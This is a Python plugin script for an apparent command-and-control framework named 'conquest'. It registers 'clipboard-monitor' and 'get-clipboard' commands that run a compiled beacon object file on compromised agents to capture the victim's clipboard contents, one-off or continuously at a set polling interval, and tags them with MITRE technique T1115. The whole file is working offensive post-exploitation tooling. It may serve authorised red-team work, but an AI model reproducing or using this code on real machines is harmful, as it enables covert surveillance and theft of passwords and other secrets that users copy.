import conquest
import os.path 

ASYNC_DLL = conquest.resources_root() + "/async-bof-loader/dist/async-bof.dll"
EXPORT_FUNC = "Run"
SCRIPT_DIR = os.path.dirname(__file__)
    
# Only register async command if the DLL exists
if os.path.exists(ASYNC_DLL):
    cmd_clipboardMonitor = (
        conquest.createCommand(name="clipboard-monitor", description="Monitor and output clipboard changes to the agent console (async).", example="clipboard-monitor --interval 2", 
                            message="Tasked agent to monitor for clipboard changes.", mitre=["T1115"])
                .addFlagInt("--interval", "interval", "Polling interval in seconds (default: 5).", False, 5)
                .setHandler(lambda agentId, cmdline, args: (
                    interval := conquest.get_int(args, 0),

                    bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                    params := conquest.bof_pack("ii", [
                        1,           # i: Monitor/Async mode
                        interval,    # i: Polling interval in seconds
                    ]),

                    conquest.execute_alias(agentId, cmdline, f"dll {ASYNC_DLL} {EXPORT_FUNC} {conquest.async_bof_pack(bof, params)}") if os.path.exists(bof)
                    else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
                ))
    ).registerToGroup("situational awareness")

# ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~ #

cmd_getClipboard = (
    conquest.createCommand(name="get-clipboard", description="Retrieve clipboard contents.", example="get-clipboard", 
                        message="Tasked agent to retrieve clipboard contents.", mitre=["T1115"])
            .setHandler(lambda agentId, cmdline, args: (
                bof := os.path.join(SCRIPT_DIR, "clipboard-monitor.x64.o"),
                params := conquest.bof_pack("ii", [
                    0,     # i: One-time request/Sync mode
                    0,     # i: Polling interval, not used in sync mode
                ]),

                conquest.execute_alias(agentId, cmdline, f"bof {bof} {params}") if os.path.exists(bof)
                else conquest.error(agentId, f"Failed to open object file: {bof}", cmdline)
            ))
    ).registerToGroup("situational awareness")